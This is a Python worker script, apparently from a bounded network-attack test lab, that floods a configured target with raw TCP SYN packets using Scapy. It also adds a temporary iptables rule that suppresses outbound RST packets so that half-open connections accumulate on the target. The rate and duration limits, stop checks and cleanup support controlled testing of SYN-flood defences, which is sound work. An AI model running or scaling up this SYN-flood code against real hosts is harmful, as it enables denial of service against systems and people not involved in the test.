"""Bounded raw SYN worker. No TCP-connect or estimated-count fallback."""
import ipaddress
import socket
import subprocess
import sys
import time
from common import main, event, result, check_stop, wait_stop, validate_port, PrerequisiteError

RST_RULE_COMMENT = "pbl4-s2-suppress-rst"
IPTABLES_ENV = {"PATH": "/usr/sbin:/usr/bin:/sbin:/bin", "LC_ALL": "C"}


def _build_rst_rule(target_ip, http_port):
    normalized_ip = str(ipaddress.IPv4Address(target_ip))
    return (
        "-p", "tcp",
        "--tcp-flags", "RST", "RST",
        "-d", normalized_ip,
        "--dport", str(http_port),
        "-m", "comment", "--comment", RST_RULE_COMMENT,
        "-j", "DROP",
    )


def _run_iptables(*args):
    return subprocess.run(
        ["iptables", *args],
        check=False,
        text=True,
        capture_output=True,
        timeout=1.5,
        env=IPTABLES_ENV,
    )


def _enable_rst_suppression(target_ip, http_port):
    """Suppress local Linux kernel outbound RST to target:http_port during real LAN S2 runs.

    Returns (rst_suppressed, installed_by_us). Falls back cleanly to (False, False) when
    running without CAP_NET_ADMIN / iptables (e.g., restricted Docker container).
    """
    if not sys.platform.startswith("linux"):
        return False, False
    rule = _build_rst_rule(target_ip, http_port)
    try:
        if _run_iptables("-C", "OUTPUT", *rule).returncode == 0:
            return True, False
        if _run_iptables("-I", "OUTPUT", "1", *rule).returncode == 0:
            return True, True
    except (FileNotFoundError, PermissionError, subprocess.SubprocessError):
        pass
    return False, False


def _disable_rst_suppression(target_ip, http_port):
    rule = _build_rst_rule(target_ip, http_port)
    try:
        for _ in range(5):
            if _run_iptables("-C", "OUTPUT", *rule).returncode != 0:
                return True
            _run_iptables("-D", "OUTPUT", *rule)
        return _run_iptables("-C", "OUTPUT", *rule).returncode != 0
    except (FileNotFoundError, PermissionError, subprocess.SubprocessError):
        return False


def execute(config):
    try:
        from scapy.all import IP, TCP, conf, RandShort
    except ImportError as exc:
        raise PrerequisiteError("Install requirements.txt (Scapy missing)") from exc
    params = config.get("parameters") or {}
    pps = params.get("pps", 50)
    duration = params.get("duration_sec", 5)
    if type(pps) is not int or not 1 <= pps <= 150 or type(duration) is not int or not 1 <= duration <= 15:
        raise ValueError("Invalid SYN limits")
    http_port = validate_port(config["target"].get("http_port"), "http_port")
    target_ip = str(ipaddress.IPv4Address(config["target"]["ip"]))
    try:
        test = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
        test.close()
        sender = conf.L3socket()
    except PermissionError as exc:
        raise PrerequisiteError("Raw SYN requires CAP_NET_RAW; no substitute traffic was sent") from exc
    sent = 0
    started = time.monotonic()
    next_report = started + 1
    rst_suppressed = False
    installed_rst_rule = False
    try:
        rst_suppressed, installed_rst_rule = _enable_rst_suppression(target_ip, http_port)
        if installed_rst_rule:
            config["cleanup_pending"] = True
        while sent < pps * duration and time.monotonic() - started < duration:
            check_stop()
            packet = IP(dst=target_ip) / TCP(sport=int(RandShort()), dport=http_port, flags="S")
            sender.send(packet)
            sent += 1
            now = time.monotonic()
            if now >= next_report:
                event(config, "progress", stage="SYN_SEND", measurements={"send_calls_succeeded": sent})
                next_report = now + 1
            wait_stop(max(0.0, started + sent / pps - time.monotonic()))
    finally:
        sender.close()
        if installed_rst_rule:
            config["cleanup_pending"] = not _disable_rst_suppression(target_ip, http_port)
    note = (
        "Outbound kernel RST suppressed via scoped iptables OUTPUT rule during run and cleaned up on exit"
        if rst_suppressed
        else "Local kernel may send RST to unsolicited SYN-ACK (CAP_NET_ADMIN/iptables unavailable); do not infer SYN backlog saturation from send count"
    )
    return result("Raw SYN send operations completed; Target/Client evidence is required to assess impact", {
        "send_calls_succeeded": sent, "duration_sec": round(time.monotonic() - started, 3),
        "traffic_mode": "RAW_SYN", "outbound_rst_suppressed": rst_suppressed,
        "target_received": None, "syn_recv_peak": None,
        "firewall_drops": None, "defense_effectiveness": "NOT_ASSESSED",
        "note": note,
    }, cleanup_pending=bool(config.get("cleanup_pending")))


if __name__ == "__main__":
    sys.exit(main("S2", execute))
